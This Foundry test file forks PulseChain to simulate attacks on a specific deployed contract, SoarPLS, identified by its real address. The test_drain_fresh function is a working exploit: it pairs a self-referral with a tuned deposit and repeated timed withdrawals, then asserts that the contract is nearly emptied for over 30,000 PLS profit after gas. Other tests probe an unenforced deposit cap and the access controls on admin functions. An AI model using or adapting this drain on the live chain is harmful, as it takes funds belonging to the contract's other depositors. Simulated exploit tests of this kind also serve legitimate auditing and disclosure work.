// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface ISoarPLS {
    function invest(address referrer, uint8 plan) external payable;
    function withdraw() external;
    function getUserDividends(address user, int8 plan) external view returns (uint256);
    function getUserAmountOfDeposits(address user) external view returns (uint256);
    function getUserTotalWithdrawn(address user) external view returns (uint256);
    function getUserReferralBonus(address user) external view returns (uint256);
    function getContractBalance() external view returns (uint256);
    function getPlansLength() external view returns (uint256);
    function getPlanInfo(uint8 plan) external view returns (uint256, uint256, uint256, uint256, bool);
    function totalInvested() external view returns (uint256);
    function totalInvestorCount() external view returns (uint256);
    function PROJECT_FEE() external view returns (uint256);
    function INVEST_FEE() external view returns (uint256);
    function REFERRAL_PERCENT() external view returns (uint256);
    function SUSTAINABILITY_TAX() external view returns (uint256);
    function CUTOFF_STEP() external view returns (uint256);
    function WITHDRAW_COOLDOWN() external view returns (uint256);
    function getAll() external;
    function CHANGE_OWNERSHIP(address) external;
}

contract SoarPLSFreshTest is Test {
    ISoarPLS constant SOAR = ISoarPLS(0xb29201EBB420b28Bb43052Ad58C23F43d6899F51);
    uint256 constant PIN = 28443022;
    bytes32 constant RUNTIME_KECCAK = 0xb378d31d2748363354acaf9c6bd66486e89a2080d22c99749ddf35a14fb06707;
    address constant OWNER = 0x1Ea19EEF3d343BdD41295Fa51cEde4afDEA91769;
    address constant FEE_RECEIVER = 0x9Db7e2BFe12AB0aa5F967dc32c5e8896e7Dc7739;
    address constant A = address(0xA11CE);
    address constant B = address(0xB0B);

    function setUp() public { vm.createSelectFork("pulsechain", PIN); }

    function test_fresh_state() public {
        assertEq(keccak256(address(SOAR).code), RUNTIME_KECCAK);
        assertEq(address(SOAR).balance, 35195578511718750000000);
        assertEq(SOAR.PROJECT_FEE(), 1000);
        assertEq(SOAR.INVEST_FEE(), 1800);
        assertEq(SOAR.REFERRAL_PERCENT(), 200);
        assertEq(SOAR.SUSTAINABILITY_TAX(), 1000);
        assertEq(SOAR.CUTOFF_STEP(), 604800);
        assertEq(SOAR.WITHDRAW_COOLDOWN(), 432000);
        assertEq(SOAR.totalInvested(), 132770000000000000000000);
        assertEq(SOAR.totalInvestorCount(), 10);
        assertEq(vm.load(address(SOAR), bytes32(uint256(16))), bytes32(uint256(uint160(OWNER))));
        assertEq(vm.load(address(SOAR), bytes32(uint256(17))), bytes32(uint256(uint160(FEE_RECEIVER))));
        (uint256 t2,uint256 p2,uint256 min2,uint256 max2,bool a2)=SOAR.getPlanInfo(2);
        emit log_named_uint("plan2_days", t2); emit log_named_uint("plan2_bps", p2);
        emit log_named_uint("plan2_min_raw", min2); emit log_named_uint("plan2_max_raw", max2);
        assertTrue(a2);
        emit log_named_uint("pin_basefee", block.basefee);
        emit log_named_uint("pin_timestamp", block.timestamp);
    }

    function test_drain_fresh() public {
        uint256 X = 12144780000000000000000; // 12,144.78 PLS (optimal threshold)
        uint256 initial = address(SOAR).balance;
        vm.deal(A, 1 ether); vm.deal(B, X + 1 ether);
        uint256 start = A.balance + B.balance;
        uint256 gasUsed;
        uint256 g0 = gasleft();
        vm.prank(A); SOAR.invest(address(0), 0);
        gasUsed += g0 - gasleft();
        uint256 t0 = block.timestamp;
        g0 = gasleft();
        vm.prank(B); SOAR.invest{value: X}(A, 2);
        gasUsed += g0 - gasleft();
        emit log_named_uint("contract_after_deposit", address(SOAR).balance);
        emit log_named_uint("A_referral_bonus", SOAR.getUserReferralBonus(A));
        for (uint256 i=1;i<=28;i++) {
            vm.warp(t0 + i*7 days);
            if (i==1) { g0=gasleft(); vm.prank(A); SOAR.withdraw(); gasUsed += g0-gasleft(); }
            g0=gasleft(); vm.prank(B); SOAR.withdraw(); gasUsed += g0-gasleft();
        }
        vm.warp(t0 + 201 days);
        g0=gasleft(); vm.prank(B); SOAR.withdraw(); gasUsed += g0-gasleft();
        uint256 profit = (A.balance + B.balance) - start;
        emit log_named_uint("initial_contract", initial);
        emit log_named_uint("contract_end", address(SOAR).balance);
        emit log_named_uint("A_final", A.balance);
        emit log_named_uint("B_final", B.balance);
        emit log_named_uint("B_total_withdrawn", SOAR.getUserTotalWithdrawn(B));
        emit log_named_uint("profit_gross", profit);
        emit log_named_uint("sim_gas_units", gasUsed);
        emit log_named_uint("basefee", block.basefee);
        emit log_named_uint("gas_cost_wei", gasUsed * block.basefee);
        emit log_named_uint("profit_after_gas", profit - gasUsed * block.basefee);
        assertGt(profit, 30000 ether);
        assertLt(address(SOAR).balance, 100 ether);
    }

    function test_single_cycle_negative_and_no_max_enforced() public {
        // X far above the plan2 max field (16.935 PLS) succeeds -> max field is not enforced
        vm.deal(B, 2000 ether);
        vm.prank(B); SOAR.invest{value: 1000 ether}(address(0), 2);
        assertGt(SOAR.getUserAmountOfDeposits(B), 0);
        uint256 before = B.balance;
        skip(7 days);
        vm.prank(B); SOAR.withdraw();
        uint256 got = B.balance - before;
        emit log_named_uint("single_cycle_got", got);
        assertLt(got, 1000 ether);
        // admin gated
        vm.prank(A);
        vm.expectRevert();
        SOAR.getAll();
        vm.prank(A);
        vm.expectRevert();
        SOAR.CHANGE_OWNERSHIP(A);
    }

    function test_short_duration_break_even() public {
        // measure cumulative withdrawal after N weeks for a deposit; find break-even vs deposit
        vm.deal(B, 100 ether);
        uint256 dep = 100 ether;
        vm.prank(B); SOAR.invest{value: dep}(address(0), 2);
        uint256 t0 = block.timestamp;
        uint256 cumulative;
        for (uint256 i=1;i<=29;i++) {
            if (i<=28) vm.warp(t0 + i*7 days); else vm.warp(t0 + 201 days);
            if (i>1 && i<=8) { /* need 5d cooldown from previous = ok for 7d */ }
            vm.prank(B); SOAR.withdraw();
            uint256 nw = SOAR.getUserTotalWithdrawn(B);
            if (i<=10) { emit log_named_uint("week", i); emit log_named_uint("cum_withdrawn", nw); }
            cumulative = nw;
        }
        emit log_named_uint("final_cum_withdrawn", cumulative);
    }
}
